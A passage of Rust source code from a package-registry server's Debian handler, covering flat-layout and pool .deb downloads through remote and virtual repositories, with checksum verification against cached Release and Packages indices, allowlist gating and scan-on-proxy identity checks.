            if first_flat_layout_decision(repo.id, "dists-on-flat-upstream") {
                tracing::warn!(
                    repo_key = %repo_key,
                    upstream = %crate::services::proxy_service::redact_url_for_diagnostics(upstream_url),
                    "debian remote: upstream has no dists/<suite> tree but serves a flat \
                     repository ({name} at its root); apt must use the flat sources form \
                     `deb <url>/debian/{repo_key}/ /` (#4619)"
                );
            }
            return flat_layout_hint(repo_key);
        }
    }
    response
}

/// Tier A for a flat index: verify `content` against the SHA-256 table of the
/// signed `Release` in the index's suite directory and, on a mismatch, evict
/// the cached copy and answer 502. Best-effort like the suite layout: no
/// loadable `Release` (or a path it does not list) serves the fetch unchanged.
async fn enforce_flat_integrity(
    proxy: &ProxyService,
    repo_id: uuid::Uuid,
    repo_key: &str,
    upstream_url: &str,
    path: &str,
    content: &[u8],
) -> Result<(), Response> {
    let suite_dir = flat_suite_dir(path);
    let Some(table) = load_release_checksums_at(
        proxy,
        repo_id,
        repo_key,
        upstream_url,
        suite_dir,
        FLAT_EPOCH_DISTRIBUTION,
    )
    .await
    else {
        return Ok(());
    };
    reject_unverified_index(
        proxy,
        repo_key,
        path,
        &table,
        flat_release_relative(path, suite_dir),
        content,
    )
    .await
}

/// The cached flat `Packages` indices that can describe `package_path`: the
/// ones in the repository root and in each directory above the package (the
/// `Filename:` of a flat index is relative to the repository URI, and the
/// index normally sits at or above the package).
fn flat_packages_index_candidates(package_path: &str) -> Vec<String> {
    let mut dirs = vec![String::new()];
    let mut prefix = String::new();
    let mut segments: Vec<&str> = package_path.split('/').collect();
    segments.pop();
    for seg in segments {
        if !prefix.is_empty() {
            prefix.push('/');
        }
        prefix.push_str(seg);
        dirs.push(prefix.clone());
    }
    let mut out = Vec::with_capacity(dirs.len() * 3);
    for dir in &dirs {
        for leaf in ["Packages", "Packages.gz", "Packages.xz"] {
            out.push(flat_release_path(dir, leaf));
        }
    }
    out
}

/// Tier B for a flat package: the SHA-256 a cached flat `Packages` index
/// records for `package_path`, or `None` when no cached index covers it (the
/// download then keeps the Content-Length-gated cache commit, as for `pool/`).
async fn resolve_flat_expected_checksum(
    proxy: &ProxyService,
    repo_key: &str,
    package_path: &str,
) -> crate::error::Result<Option<String>> {
    let dotted = format!("./{package_path}");
    for cache_path in flat_packages_index_candidates(package_path) {
        let Ok(Some(proxy_helpers::CachedBody { content: bytes, .. })) = proxy
            .get_cached_artifact_by_path(repo_key, &cache_path)
            .await
        else {
            continue;
        };
        let digest = crate::services::storage_service::StorageService::calculate_hash(&bytes);
        let Some(map) = parsed_packages_index(&digest, &cache_path, &bytes).await? else {
            continue;
        };
        if let Some(sha) = resolve_pool_deb_checksum(&map, package_path)
            .or_else(|| resolve_pool_deb_checksum(&map, &dotted))
        {
            return Ok(Some(sha));
        }
    }
    Ok(None)
}

/// Default Content-Type for a flat-layout response.
fn flat_content_type(kind: FlatRequestKind, path: &str) -> String {
    match kind {
        FlatRequestKind::ReleaseDocument => "text/plain; charset=utf-8".to_string(),
        FlatRequestKind::ReleaseSignature => "application/pgp-signature".to_string(),
        FlatRequestKind::Package => DEBIAN_BINARY_CONTENT_TYPE.to_string(),
        FlatRequestKind::Index => content_type_for_dists_path(path),
    }
}

/// `GET /debian/{repo_key}/{file}`: a file at the root of a flat repository.
async fn flat_root_file(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path((repo_key, file)): Path<(String, String)>,
    ctx: crate::api::middleware::download_telemetry::DownloadContext,
) -> Result<Response, Response> {
    flat_dispatch(&state, auth.as_ref(), &repo_key, &file, &ctx).await
}

/// `GET /debian/{repo_key}/{dir}/{*rest}`: a file below the root of a flat
/// repository (an exact-path suite's indices, or a package such as
/// `amd64/kubectl_1.34.0-1.1_amd64.deb`).
async fn flat_nested_file(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path((repo_key, dir, rest)): Path<(String, String, String)>,
    ctx: crate::api::middleware::download_telemetry::DownloadContext,
) -> Result<Response, Response> {
    let path = format!("{dir}/{rest}");
    flat_dispatch(&state, auth.as_ref(), &repo_key, &path, &ctx).await
}

async fn flat_dispatch(
    state: &SharedState,
    auth: Option<&AuthExtension>,
    repo_key: &str,
    raw_path: &str,
    ctx: &crate::api::middleware::download_telemetry::DownloadContext,
) -> Result<Response, Response> {
    let repo = resolve_debian_repo(&state.db, repo_key).await?;
    // #4365 item 3: the flat path is the upstream path and the proxy-cache
    // key of a proxying repository (hosted ones answer 404 below anyway).
    reject_ambiguous_debian_segments(&repo, &[raw_path])?;
    if repo.repo_type == RepositoryType::Remote {
        flat_remote(state, &repo, repo_key, raw_path, ctx).await
    } else if repo.repo_type == RepositoryType::Virtual {
        flat_virtual(state, auth, &repo, raw_path, ctx).await
    } else {
        // A hosted repository publishes the suite layout only.
        Err((StatusCode::NOT_FOUND, "Not found").into_response())
    }
}

async fn flat_remote(
    state: &SharedState,
    repo: &RepoInfo,
    repo_key: &str,
    raw_path: &str,
    ctx: &crate::api::middleware::download_telemetry::DownloadContext,
) -> Result<Response, Response> {
    let (Some(upstream_url), Some(proxy)) = (&repo.upstream_url, state.proxy_service.as_deref())
    else {
        return Err((StatusCode::NOT_FOUND, "Not found").into_response());
    };
    let filter = load_debian_filter(&state.db, repo.id).await?;
    let (path, kind) = gate_flat_request(&filter, upstream_url, raw_path)?;
    if first_flat_layout_decision(repo.id, "flat-served") {
        tracing::info!(
            repo_key = %repo_key,
            reason = flat_layout_reason(&filter),
            "debian remote: serving the flat repository layout (#4619)"
        );
    }
    let (content, upstream_ct) = match kind {
        FlatRequestKind::Package => {
            // #4111: scan-on-proxy for the flat layout's packages.
            // A Remote needs no caller authorization for its own upstream.
            if let Some(served) = serve_scanned_deb_download(
                state,
                None,
                repo,
                DebPackageRoute::Flat {
                    path: &path,
                    raw_path,
                },
                ctx,
            )
            .await?
            {
                return served;
            }
            let expected = resolve_flat_expected_checksum(proxy, repo_key, &path)
                .await
                .map_err(|e| e.into_response())?;
            let result = proxy_helpers::proxy_fetch_streaming_with_cache_key_verified(
                proxy,
                repo.id,
                repo_key,
                upstream_url,
                &path,
                &path,
                expected,
                RepositoryFormat::Debian,
                ctx.is_head,
            )
            .await?;
            proxy_helpers::record_proxy_download(state, repo.id, repo_key, &path, ctx).await;
            return proxy_helpers::stream_fetch_result(result, DEBIAN_BINARY_CONTENT_TYPE, None);
        }
        FlatRequestKind::ReleaseDocument => {
            let pseudo_repo = proxy_helpers::build_remote_repo(repo.id, repo_key, upstream_url);
            let _budget_permit = proxy_helpers::proxy_metadata_budget()
                .reserve(proxy_helpers::LARGE_METADATA_MAX_BYTES)
                .await;
            let (content, ct, changed) = proxy
                .fetch_dists_with_revalidation(
                    &pseudo_repo,
                    &path,
                    FLAT_EPOCH_DISTRIBUTION,
                    DEFAULT_DISTS_INDEX_TTL_SECS,
                )
                .await
                .map_err(map_proxy_err)?;
            if changed {
                signed_release_cache_invalidate(state, repo_key, FLAT_EPOCH_DISTRIBUTION).await;
            }
            (content, ct)
        }
        FlatRequestKind::ReleaseSignature | FlatRequestKind::Index => {
            maybe_invalidate_by_epoch(proxy, repo_key, FLAT_EPOCH_DISTRIBUTION, &path).await;
            let proxy_repo = proxy_helpers::build_remote_repo_with_format(
                repo.id,
                repo_key,
                upstream_url,
                RepositoryFormat::Debian,
            );
            // #2684: buffered index, bounded by the shared metadata budget.
            let _budget_permit = proxy_helpers::proxy_metadata_budget()
                .reserve(proxy_helpers::LARGE_METADATA_MAX_BYTES)
                .await;
            let (content, ct) = proxy
                .fetch_artifact_capped(&proxy_repo, &path, proxy_helpers::LARGE_METADATA_MAX_BYTES)
                .await
                .map_err(map_proxy_err)?;
            if kind == FlatRequestKind::Index {
                enforce_flat_integrity(proxy, repo.id, repo_key, upstream_url, &path, &content)
                    .await?;
            }
            (content, ct)
        }
    };
    Ok(build_dists_response(
        content,
        upstream_ct,
        &flat_content_type(kind, &path),
    ))
}

/// A virtual repository answers a flat request from its Remote members in
/// priority order, each gated on its own filter (#2727) and narrowed to the
/// members the caller may read (#3323), like the suite layout.
async fn flat_virtual(
    state: &SharedState,
    auth: Option<&AuthExtension>,
    repo: &RepoInfo,
    raw_path: &str,
    ctx: &crate::api::middleware::download_telemetry::DownloadContext,
) -> Result<Response, Response> {
    let members = proxy_helpers::authorized_virtual_members(&state.db, auth, repo.id).await?;
    let Some(proxy) = state.proxy_service.as_deref() else {
        return Err((StatusCode::NOT_FOUND, "Not found").into_response());
    };
    let mut allowed = Vec::new();
    for member in members {
        let Some(base) = remote_member_upstream(&member) else {
            continue;
        };
        let Ok(filter) = load_debian_filter(&state.db, member.id).await else {
            continue;
        };
        if let Ok((path, kind)) = gate_flat_request(&filter, base, raw_path) {
            allowed.push((member, path, kind));
        }
    }
    let Some((_, path, kind)) = allowed.first().cloned() else {
        return Err((StatusCode::NOT_FOUND, "Not found").into_response());
    };

    if kind == FlatRequestKind::Package {
        // #4111: scan-on-proxy over the members whose own allowlist admits
        // the path (the walk asks each member again).
        if let Some(served) = serve_scanned_deb_download(
            state,
            auth,
            repo,
            DebPackageRoute::Flat {
                path: &path,
                raw_path,
            },
            ctx,
        )
        .await?
        {
            return served;
        }
        let members = allowed.into_iter().map(|(m, _, _)| m).collect();
        // #5810: no member scans; the virtual's member-fallback policy.
        let fallback = proxy_helpers::virtual_member_fallback(&state.db, repo.id).await;
        let result = proxy_helpers::resolve_virtual_download_from_members(
            members,
            fallback,
            Some(proxy),
            &path,
            Some(ctx),
            |_member_id, _location| async {
                Err((StatusCode::NOT_FOUND, "Not found").into_response())
            },
        )
        .await?;
        let filename = path.rsplit('/').next().unwrap_or(&path).to_string();
        return proxy_helpers::stream_fetch_result(
            result,
            DEBIAN_BINARY_CONTENT_TYPE,
            Some(&filename),
        );
    }

    let mut first_err: Option<Response> = None;
    for (member, path, kind) in &allowed {
        let Some(upstream_url) = remote_member_upstream(member) else {
            continue;
        };
        let fetched = if *kind == FlatRequestKind::ReleaseDocument {
            let pseudo_repo =
                proxy_helpers::build_remote_repo(member.id, &member.key, upstream_url);
            proxy
                .fetch_dists_with_revalidation(
                    &pseudo_repo,
                    path,
                    FLAT_EPOCH_DISTRIBUTION,
                    DEFAULT_DISTS_INDEX_TTL_SECS,
                )
                .await
                .map(|(content, ct, _changed)| (content, ct))
        } else {
            maybe_invalidate_by_epoch(proxy, &member.key, FLAT_EPOCH_DISTRIBUTION, path).await;
            let proxy_repo = proxy_helpers::build_remote_repo_with_format(
                member.id,
                &member.key,
                upstream_url,
                RepositoryFormat::Debian,
            );
            proxy
                .fetch_artifact_capped(&proxy_repo, path, proxy_helpers::LARGE_METADATA_MAX_BYTES)
                .await
        };
        match fetched {
            Ok((content, ct)) => {
                return Ok(build_dists_response(
                    content,
                    ct,
                    &flat_content_type(*kind, path),
                ));
            }
            Err(crate::error::AppError::NotFound(_)) => continue,
            Err(e) => {
                first_err.get_or_insert(map_proxy_err(e));
            }
        }
    }
    Err(first_err.unwrap_or_else(|| (StatusCode::NOT_FOUND, "Not found").into_response()))
}

// ---------------------------------------------------------------------------
// GET /debian/{repo_key}/pool/{component}/*path -- Download .deb
// ---------------------------------------------------------------------------

async fn pool_download(
    State(state): State<SharedState>,
    Extension(auth): Extension<Option<AuthExtension>>,
    Path((repo_key, component, path)): Path<(String, String, String)>,
    ctx: crate::api::middleware::download_telemetry::DownloadContext,
) -> Result<Response, Response> {
    let repo = resolve_debian_repo(&state.db, &repo_key).await?;
    // #4365 item 3: on a proxying repository the component and path are the
    // upstream path and the proxy-cache key, so an ambiguous one is a 400
    // before anything is fetched, scanned or not.
    reject_ambiguous_debian_segments(&repo, &[&component, &path])?;

    // #2460 P2: pre-fetch allowlist gate for pool downloads, gating on the
    // reqwest-normalised path. Gates the component and the architecture (derived
    // from the `.deb` filename, fail-closed when unparseable). An empty filter
    // permits everything.
    if let Some(base) = repo_remote_upstream(&repo) {
        let filter = load_debian_filter(&state.db, repo.id).await?;
        gate_debian_pool(&filter, base, &component, &path)?;
    }

    let artifact_path = format!("pool/{}/{}", component, path);

    let artifact = sqlx::query!(
        r#"
        SELECT id, storage_key, size_bytes, checksum_sha256
        FROM artifacts
        WHERE repository_id = $1
          AND is_deleted = false
          AND path = $2
        LIMIT 1
        "#,
        repo.id,
        artifact_path
    )
    .fetch_optional(&state.db)
    .await
    .map_err(crate::api::handlers::db_err)?;
    // #6433: a proxy-cache row nothing vouches for is no row (the proxy path
    // below resolves it); a held or refused one is the gate's answer.
    let artifact = proxy_helpers::vouched_row(&state, repo.id, artifact, |a| {
        proxy_helpers::ServedRowRef::new(&a.storage_key, Some(a.size_bytes))
    })
    .await?
    .ok_or_else(|| (StatusCode::NOT_FOUND, "Package not found").into_response());

    let artifact = match artifact {
        Ok(a) => a,
        Err(not_found) => {
            // #4111: scan-on-proxy, Remote and Virtual. `None` when the file
            // is not gated or nothing scans: the paths below are untouched.
            if let Some(served) = serve_scanned_deb_download(
                &state,
                auth.as_ref(),
                &repo,
                DebPackageRoute::Pool {
                    component: &component,
                    path: &path,
                },
                &ctx,
            )
            .await?
            {
                return served;
            }
            if repo.repo_type == RepositoryType::Remote {
                if let (Some(ref upstream_url), Some(ref proxy)) =
                    (&repo.upstream_url, &state.proxy_service)
                {
                    let upstream_path = format!("pool/{}/{}", component, path);
                    // #895: stream .deb bodies. Default Content-Type
                    // matches the IANA registration for Debian packages
                    // (apt clients don't care; the registration just
                    // gives downstream proxies a meaningful Content-Type
                    // when upstream omits it).
                    //
                    // #2459 Tier B: gate the proxy-cache commit on the
                    // SHA-256 the cached Packages index records for this
                    // `Filename`. A body that does not match is still
                    // streamed to the client (which verifies it itself)
                    // but never persisted, so a mismatching upstream cannot
                    // poison the cache. The body STAYS streamed — it is
                    // never buffered (#1608). `None` (no covering Packages
                    // index cached) preserves the prior cache behaviour.
                    let expected_checksum = resolve_pool_expected_checksum(
                        &state.db,
                        proxy,
                        repo.id,
                        &repo_key,
                        &component,
                        &artifact_path,
                    )
                    .await
                    .map_err(|e| e.into_response())?;
                    let result = proxy_helpers::proxy_fetch_streaming_with_cache_key_verified(
                        proxy,
                        repo.id,
                        &repo_key,
                        upstream_url,
                        &upstream_path,
                        &upstream_path,
                        expected_checksum,
                        RepositoryFormat::Debian,
                        ctx.is_head,
                    )
                    .await?;
                    // #3446: count the proxied `.deb`. `upstream_path` is also
                    // the proxy-cache key this fetch commits under, so the
                    // recorded (repo, path) matches the catalog row the
                    // artifact listing reads its `download_count` from.
                    proxy_helpers::record_proxy_download(
                        &state,
                        repo.id,
                        &repo_key,
                        &upstream_path,
                        &ctx,
                    )
                    .await;
                    return proxy_helpers::stream_fetch_result(
                        result,
                        DEBIAN_BINARY_CONTENT_TYPE,
                        None,
                    );
                }
            }

            // Virtual repo: try each member in priority order
            if repo.repo_type == RepositoryType::Virtual {
                // #2727: enforce EACH member's own pool (component/arch)
                // allowlist before it can serve a `.deb` through the virtual
                // repo. A Remote member whose filter excludes the requested pool
                // path — or whose filter cannot be loaded — is dropped from the
                // candidate set (treated as deny), exactly as a direct member
                // fetch would 404, while members that DO allow the path still
                // aggregate. Fail-closed per member: a filter-load error skips
                // only that member, it does not fail the whole request open.
                let members = proxy_helpers::fetch_virtual_members(&state.db, repo.id).await?;
                // #3178: authorize the member set against the CALLER before any
                // format-specific filtering, so a member this caller could not
                // read directly can never reach the byte resolver.
                let members = proxy_helpers::try_authorize_virtual_members_or_challenge(
                    &state.db,
                    auth.as_ref(),
                    repo.id,
                    members,
                )
                .await?;
                let mut allowed_members = Vec::with_capacity(members.len());
                for member in members {
                    match remote_member_upstream(&member) {
                        Some(base) => {
                            let filter = match load_debian_filter(&state.db, member.id).await {
                                Ok(f) => f,
                                Err(_) => continue,
                            };
                            if gate_debian_pool(&filter, base, &component, &path).is_ok() {
                                allowed_members.push(member);
                            }
                        }
                        // Non-Remote members (Local/Staging) serve hosted
                        // content the proxy allowlist does not apply to —
                        // matching the direct-repo path, which only gates repos
                        // with a Remote upstream.
                        None => allowed_members.push(member),
                    }
                }

                let db = state.db.clone();
                let upstream_path = format!("pool/{}/{}", component, path);
                let artifact_path_clone = artifact_path.clone();
                let fallback = proxy_helpers::virtual_member_fallback(&state.db, repo.id).await;
                let result = proxy_helpers::resolve_virtual_download_from_members(
                    allowed_members,
                    fallback,
                    state.proxy_service.as_deref(),
                    &upstream_path,
                    Some(&ctx),
                    |member_id, location| {
                        let db = db.clone();
                        let state = state.clone();
                        let path = artifact_path_clone.clone();
                        async move {
                            proxy_helpers::local_fetch_by_path(
                                &db, &state, member_id, &location, &path,
                            )
                            .await
                        }
                    },
                )
                .await?;

                let filename = path.rsplit('/').next().unwrap_or(&path);
                return proxy_helpers::stream_fetch_result(
                    result,
                    DEBIAN_BINARY_CONTENT_TYPE,
                    Some(filename),
                );
            }

            return Err(not_found);
        }
    };

    let storage = state
        .storage_for_repo(&repo.storage_location())
        .map_err(|e| e.into_response())?;
    // Check quarantine status before serving
    crate::services::quarantine_service::check_artifact_download(&state.db, artifact.id)
        .await
        .map_err(|e| e.into_response())?;

    let filename = path.rsplit('/').next().unwrap_or(&path);
    let route = DebPackageRoute::Pool {
        component: &component,
        path: &path,
    };
    // #5076: a row a scanning Remote holds goes through the scan gate,
    // graded as the proxied file would be. Pool metadata (`.dsc`, ...) is
    // not gated there either.
    let proxy_helpers::StoredRowBody { body: stream, scan } =
        if deb_serve_key(&route.upstream_path()).scannable {
            let release = stored_deb_release(&state, &repo, route).await?;
            proxy_helpers::open_stored_row(
                &state,
                storage.as_ref(),
                &proxy_helpers::StoredRow {
                    repo: &repo,
                    filename,
                    artifact_id: artifact.id,
                    storage_key: &artifact.storage_key,
                    size_bytes: artifact.size_bytes,
                    is_head: ctx.is_head,
                },
                DebPackage {
                    release,
                    expected_sha256: None,
                },
            )
            .await?
        } else {
            let body = storage
                .get_stream(&artifact.storage_key)
                .await
                .map_err(|e| crate::api::handlers::storage_err_plain(&e))?;
            proxy_helpers::StoredRowBody {
                body: proxy_helpers::verify_opened_row(
                    &state.db,
                    &repo,
                    artifact.id,
                    ctx.is_head,
                    body,
                )
                .await?,
                scan: None,
            }
        };

    // Record download
    crate::services::artifact_service::record_download_revision(
        artifact.id,
        &ctx,
        Some(&artifact.checksum_sha256),
    );

    Ok(proxy_helpers::StoredRowBody::stamp(
        scan,
        Response::builder()
            .status(StatusCode::OK)
            .header(CONTENT_TYPE, DEBIAN_BINARY_CONTENT_TYPE)
            .header(
                "Content-Disposition",
                format!("attachment; filename=\"{}\"", filename),
            )
            .header(CONTENT_LENGTH, artifact.size_bytes.to_string())
            .header("X-Checksum-SHA256", &artifact.checksum_sha256)
            .body(Body::from_stream(stream))
            .unwrap(),
    ))
}

/// The release a stored package row of `repo` is graded under (#5076): the
/// one the proxied file would be graded under ([`deb_member_digest_and_release`])
/// when the repository is a Remote that scans on proxy and can reach its
/// upstream, else `None` (the version's own marker, else inconclusive, as for
/// a proxied file whose suite names no release). Only looked up for a
/// repository that gates its rows, so a hosted pull does no extra work.
async fn stored_deb_release(
    state: &SharedState,
    repo: &RepoInfo,
    route: DebPackageRoute<'_>,
) -> Result<Option<crate::services::scanner_service::OsRelease>, Response> {
    if proxy_helpers::stored_row_scan_policy(state, repo)
        .await?
        .is_none()
    {
        return Ok(None);
    }
    let (Some(upstream_url), Some(proxy)) =
        (repo.upstream_url.as_deref(), state.proxy_service.as_deref())
    else {
        return Ok(None);
    };
    let (_, release) =
        deb_member_digest_and_release(state, proxy, (repo.id, &repo.key, upstream_url), route)
            .await?;
    Ok(release)
}

// ---------------------------------------------------------------------------
// Scan-on-proxy (#4111)
// ---------------------------------------------------------------------------

/// Pool files that describe a source package rather than being one
/// (`.dsc`, `.buildinfo`, `.changes`): signed text documents, streamed
/// unscanned like the Maven POM control. Every other file under `pool/` is
/// gated: a binary package is graded as itself, and anything else (a source
/// tarball) is not a package the scanner can grade as one, so it is
/// inconclusive.
const DEB_POOL_METADATA_SUFFIXES: &[&str] = &[".dsc", ".buildinfo", ".changes"];

/// The `(cache_key, scannable)` decision for a Debian package path (#4365
/// item 1): `pool/` files except [`DEB_POOL_METADATA_SUFFIXES`], and the
/// binary packages a `dists/` or flat layout serves. A path that names a
/// binary package is one even with such a suffix after it (`x.deb/y.dsc`).
fn deb_serve_key(upstream_path: &str) -> crate::services::proxy_service::ProxyServeKey {
    let in_pool = upstream_path.trim_start_matches('/').starts_with("pool/");
    crate::services::proxy_service::proxy_serve_key(upstream_path, |file| {
        dists_path_is_package_content(upstream_path)
            || (in_pool && !DEB_POOL_METADATA_SUFFIXES.iter().any(|s| file.ends_with(s)))
    })
}

/// Which route a Debian package file is served on, which decides how a
/// member's allowlist, `Packages` digest and release are looked up.
#[derive(Clone, Copy)]
enum DebPackageRoute<'a> {
    /// `pool/{component}/{path}`.
    Pool { component: &'a str, path: &'a str },
    /// `dists/{distribution}/{dists_path}` (a vendor layout that keeps the
    /// binaries next to their index, #3596).
    Dists {
        distribution: &'a str,
        dists_path: &'a str,
    },
    /// A flat repository's package path, as `gate_flat_request` normalised
    /// it, and the raw request path each member's allowlist is asked about.
    Flat { path: &'a str, raw_path: &'a str },
}

impl DebPackageRoute<'_> {
    fn upstream_path(&self) -> String {
        match self {
            DebPackageRoute::Pool { component, path } => format!("pool/{component}/{path}"),
            DebPackageRoute::Dists {
                distribution,
                dists_path,
            } => format!("dists/{distribution}/{dists_path}"),
            DebPackageRoute::Flat { path, .. } => path.to_string(),
        }
    }
}

/// The Debian half of the generic gate (#4111): a `.deb` must be the
/// package, version and architecture its file name names, and is graded as
/// that package of `release` through the synthetic installed system the
/// scanner writes.
struct DebPackage {
    /// The release the remote's own metadata names for this file; when
    /// `None`, a stable-update or backport version (`+deb12u1`) still names
    /// one.
    release: Option<crate::services::scanner_service::OsRelease>,
    /// The SHA-256 the cached `Packages` index records (#2459 Tier B).
    expected_sha256: Option<String>,
}

impl crate::api::handlers::proxy_scan_archive::ArchiveKind for DebPackage {
    const LABEL: &'static str = "debian package";
    const CONTENT_TYPE: &'static str = DEBIAN_BINARY_CONTENT_TYPE;

    fn requested(&self) -> String {
        "the package file name's package, version and architecture".to_string()
    }

    fn identity(
        &self,
        filename: &str,
        bytes: &Bytes,
    ) -> crate::api::handlers::proxy_scan_archive::ArchiveIdentity {
        deb_identity(filename, bytes, self.release.clone())
    }

    fn expected_sha256(&self) -> Option<&str> {
        self.expected_sha256.as_deref()
    }
}

/// What a proxied `.deb` says about itself (#4111): its own `control` must
/// name the package, version (the file name carries no epoch) and
/// architecture of the requested file name. It is then pinned as that
/// package of the release the remote names, or the release its version names
/// (`+deb12u1`, `~bpo12+1`); with neither, it is not graded as anything. When
/// both name a Debian release and they differ (#5170), neither is trusted.
fn deb_identity(
    filename: &str,
    bytes: &Bytes,
    release: Option<crate::services::scanner_service::OsRelease>,
) -> crate::api::handlers::proxy_scan_archive::ArchiveIdentity {
    use crate::api::handlers::proxy_scan_archive::{
        deb_source_name, debian_marker_contradicting, debian_release_from_version,
        os_package_identity, read_deb_control, strip_version_epoch, ArchiveIdentity,
    };
    let Ok((name, version, arch)) = DebianHandler::parse_deb_filename(filename) else {
        return ArchiveIdentity::Unreadable(format!("{filename} is not a binary package"));
    };
    let control = match read_deb_control(bytes) {
        Ok(control) => control,
        Err(e) => return ArchiveIdentity::Unreadable(e),
    };
    if control.package != name
        || strip_version_epoch(&control.version) != version
        || control.architecture != arch
    {
        return ArchiveIdentity::Disagrees(format!(
            "control declares {} {} {}",
            control.package, control.version, control.architecture
        ));
    }
    if let Some(named) = &release {
        if let Some(marker) = debian_marker_contradicting(&control.version, named) {
            return ArchiveIdentity::Disagrees(format!(
                "version {} names Debian {marker}, its suite names {}",
                control.version,
                named.label()
            ));
        }
    }
    let release = release.or_else(|| debian_release_from_version(&control.version));
    os_package_identity(
        crate::services::scanner_service::ComponentEcosystem::Debian,
        &control.package,
        &control.version,
        &control.architecture,
        control.source.as_deref().and_then(deb_source_name),
        release,
    )
}

/// The text of the `InRelease` or `Release` cached under `dir`, expired or not:
/// the release it names does not change when its short TTL runs out.
async fn cached_apt_release_text(
    proxy: &ProxyService,
    repo_key: &str,
    dir: &str,
) -> Option<String> {
    for leaf in ["InRelease", "Release"] {
        let path = flat_release_path(dir, leaf);
        if let Ok(Some(body)) = proxy
            .get_cached_artifact_by_path_ignoring_expiry(repo_key, &path)
            .await
        {
            if let Ok(text) = String::from_utf8(body.content.to_vec()) {
                return Some(text);
            }
        }
    }
    None
}

/// The release a cached `Release` / `InRelease` under `dir` names, if one is
/// cached and names a release the scanner grades.
async fn cached_apt_release(
    proxy: &ProxyService,
    repo_key: &str,
    dir: &str,
) -> Option<crate::services::scanner_service::OsRelease> {
    let text = cached_apt_release_text(proxy, repo_key, dir).await?;
    crate::api::handlers::proxy_scan_archive::os_release_from_apt_release(&text)
}

/// The cached proxy paths under `dists/`, from the catalog when it has rows.
async fn cached_dists_paths(
    db: &PgPool,
    proxy: &ProxyService,
    repo_id: uuid::Uuid,
    repo_key: &str,
) -> Vec<String> {
    if crate::services::proxy_catalog::has_rows(db, repo_id)
        .await
        .unwrap_or(false)
    {
        crate::services::proxy_catalog::paths_under_prefixes(
            db,
            repo_id,
            &["dists/".to_string()],
            i64::MAX,
        )
        .await
        .unwrap_or_default()
    } else {
        proxy.list_cached_paths(repo_key).await
    }
}

/// The `Packages` digest and the release one Remote (a Virtual's member, or
/// the repository itself) serves a package file under (#4111). The release is
/// only ever the one the file's own suite names (#5170): another suite's would
/// grade the file against a release it may not belong to, so `None` leaves
/// [`deb_identity`] with the version's marker, else inconclusive.
async fn deb_member_digest_and_release(
    state: &SharedState,
    proxy: &ProxyService,
    (repo_id, repo_key, upstream_url): (uuid::Uuid, &str, &str),
    route: DebPackageRoute<'_>,
) -> Result<
    (
        Option<String>,
        Option<crate::services::scanner_service::OsRelease>,
    ),
    Response,
> {
    let (expected, release) = match route {
        DebPackageRoute::Pool { component, .. } => {
            let artifact_path = route.upstream_path();
            match resolve_gated_pool_index_entry(
                &state.db,
                proxy,
                (repo_id, repo_key, upstream_url),
                component,
                &artifact_path,
            )
            .await
            .map_err(IntoResponse::into_response)?
            {
                Some((sha, release)) => (Some(sha), release),
                None => (None, None),
            }
        }
        DebPackageRoute::Dists { distribution, .. } => (
            None,
            cached_apt_release(proxy, repo_key, &format!("dists/{distribution}")).await,
        ),
        DebPackageRoute::Flat { path, .. } => {
            let expected = resolve_flat_expected_checksum(proxy, repo_key, path)
                .await
                .map_err(IntoResponse::into_response)?;
            // The nearest directory above the package with a cached flat
            // `Release`, as `flat_packages_index_candidates` walks them.
            let mut release = None;
            let mut dir = path.rsplit_once('/').map_or("", |(d, _)| d);
            loop {
                if let Some(found) = cached_apt_release(proxy, repo_key, dir).await {
                    release = Some(found);
                    break;
                }
                if dir.is_empty() {
                    break;
                }
                dir = dir.rsplit_once('/').map_or("", |(d, _)| d);
            }
            (expected, release)
        }
    };
    Ok((expected, release))
}

/// Inline scan-and-block for one Debian package file from one Remote
/// repository (#4111).
#[allow(clippy::too_many_arguments)]
async fn serve_scanned_deb(
    state: &SharedState,
    proxy: &ProxyService,
    (repo_id, repo_key, upstream_url): (uuid::Uuid, &str, &str),
    cache_key: &str,
    (action, severity_gate): proxy_helpers::MemberScanPolicy,
    ctx: &crate::api::middleware::download_telemetry::DownloadContext,
    kind: DebPackage,
    disposition: Option<&str>,
) -> Result<Response, Response> {
    let filename = cache_key.rsplit('/').next().unwrap_or(cache_key);
    let req = proxy_helpers::ScannedProxyRequest {
        repo_id,
        repo_key,
        fetch_base: upstream_url,
        format: RepositoryFormat::Debian,
        source_path: cache_key,
        cache_path: cache_key,
        filename,
        action,
        severity_gate,
        ctx: Some(ctx),
    };
    let file = crate::api::handlers::proxy_scan_archive::ScannedArchive {
        proxy,
        kind,
        disposition,
    };
    proxy_helpers::serve_scanned_proxy_file(state, proxy, &req, &file).await
}

/// The scan-on-proxy arms of a Debian package download, Remote and Virtual
/// (#4111): `Ok(None)` for a file the gate does not see, or when nothing
/// scans, so the caller keeps its untouched streaming path. A Virtual's
/// Remote members are narrowed by their own allowlists first (#2727), as the
/// unscanned walk narrows them.
async fn serve_scanned_deb_download(
    state: &SharedState,
    auth: Option<&AuthExtension>,
    repo: &RepoInfo,
    route: DebPackageRoute<'_>,
    ctx: &crate::api::middleware::download_telemetry::DownloadContext,
) -> Result<Option<Result<Response, Response>>, Response> {
    use crate::api::handlers::proxy_scan_archive::{LocalLookup, ScannedRoute};
    let upstream_path = route.upstream_path();
    let serve_key = deb_serve_key(&upstream_path);
    if !serve_key.scannable {
        return Ok(None);
    }
    let Some(proxy) = state.proxy_service.as_deref() else {
        return Ok(None);
    };
    let cache_key = serve_key.cache_key.as_str();
    let filename = cache_key.rsplit('/').next().unwrap_or(cache_key);
    let scanned_route = ScannedRoute {
        upstream_path: cache_key,
        lookup: LocalLookup::ExactPath(&upstream_path),
        default_content_type: DEBIAN_BINARY_CONTENT_TYPE,
        virtual_disposition: Some(filename),
    };
    let keep = |member: &crate::models::repository::Repository| {
        let member = member.clone();
        async move {
            let Some(base) = remote_member_upstream(&member) else {
                // Hosted members serve hosted content the proxy allowlist
                // does not apply to; a flat walk has Remote members only.
                return !matches!(route, DebPackageRoute::Flat { .. });
            };
            let Ok(filter) = load_debian_filter(&state.db, member.id).await else {
                return false;
            };
            match route {
                DebPackageRoute::Pool { component, path } => {
                    gate_debian_pool(&filter, base, component, path).is_ok()
                }
                DebPackageRoute::Dists {
                    distribution,
                    dists_path,
                } => {
                    virtual_member_dists_allowed(
                        state,
                        proxy,
                        &member,
                        base,
                        distribution,
                        dists_path,
                    )
                    .await
                }
